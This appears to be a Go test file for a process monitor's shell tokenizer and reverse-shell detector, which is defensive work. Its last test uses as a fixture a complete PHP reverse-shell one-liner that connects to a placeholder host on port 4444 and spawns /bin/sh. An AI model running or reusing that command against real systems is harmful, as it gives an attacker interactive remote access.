package monitor

import (
	"reflect"
	"testing"
)

func TestSplitShellCommands(t *testing.T) {
	for _, tc := range []struct {
		code string
		want []string
	}{
		{"a; b && c || d | e & f", []string{"a", "b", "c", "d", "e", "f"}},
		{"a\nb", []string{"a", "b"}},
		{"x=$(a) `b` (c)", []string{"x=$", "a", "b", "c"}},
		{`grep 'a; b' "c | d" e\;f`, []string{`grep 'a; b' "c | d" e\;f`}},
		{`echo "a \" ; b"; c`, []string{`echo "a \" ; b"`, "c"}},
		{"echo 'open", []string{"echo 'open"}},
	} {
		if got := splitShellCommands(tc.code); !reflect.DeepEqual(got, tc.want) {
			t.Errorf("splitShellCommands(%q) = %q, want %q", tc.code, got, tc.want)
		}
	}
}

func TestNextShellWord(t *testing.T) {
	for _, tc := range []struct {
		s    string
		want []string
	}{
		{"  a\tb\nc ", []string{"a", "b", "c"}},
		{`'bash -i' x`, []string{"bash -i", "x"}},
		{`"a \"b\" \$c \d" e`, []string{`a "b" $c \d`, "e"}},
		{`a\ b c`, []string{"a b", "c"}},
		{`'b'ash"" -i`, []string{"bash", "-i"}},
		{`"open`, []string{"open"}},
		{`end\`, []string{"end"}},
	} {
		var got []string
		for pos := 0; ; {
			w, _, end, ok := nextShellWord(tc.s, pos)
			if !ok {
				break
			}
			got = append(got, w)
			pos = end
		}
		if !reflect.DeepEqual(got, tc.want) {
			t.Errorf("nextShellWord words of %q = %q, want %q", tc.s, got, tc.want)
		}
	}
}

// A php -R reverse shell carries fsockopen in its code, so it is strong: the
// reverse_shell_one_liners knob must not downgrade it to the php -r one-liner.
func TestDetectReverseShells_PhpLineCodeIsStrong(t *testing.T) {
	cmd := `php -R $s=fsockopen("evilhost",4444);exec("/bin/sh -i <&3 >&3");`
	threats := DetectReverseShells([]Process{{PID: 1, User: "1000", Name: "php", Command: cmd}})
	if len(threats) != 1 || threats[0].Class != ReverseShellClassStrong {
		t.Fatalf("threats = %+v, want one strong threat", threats)
	}
}
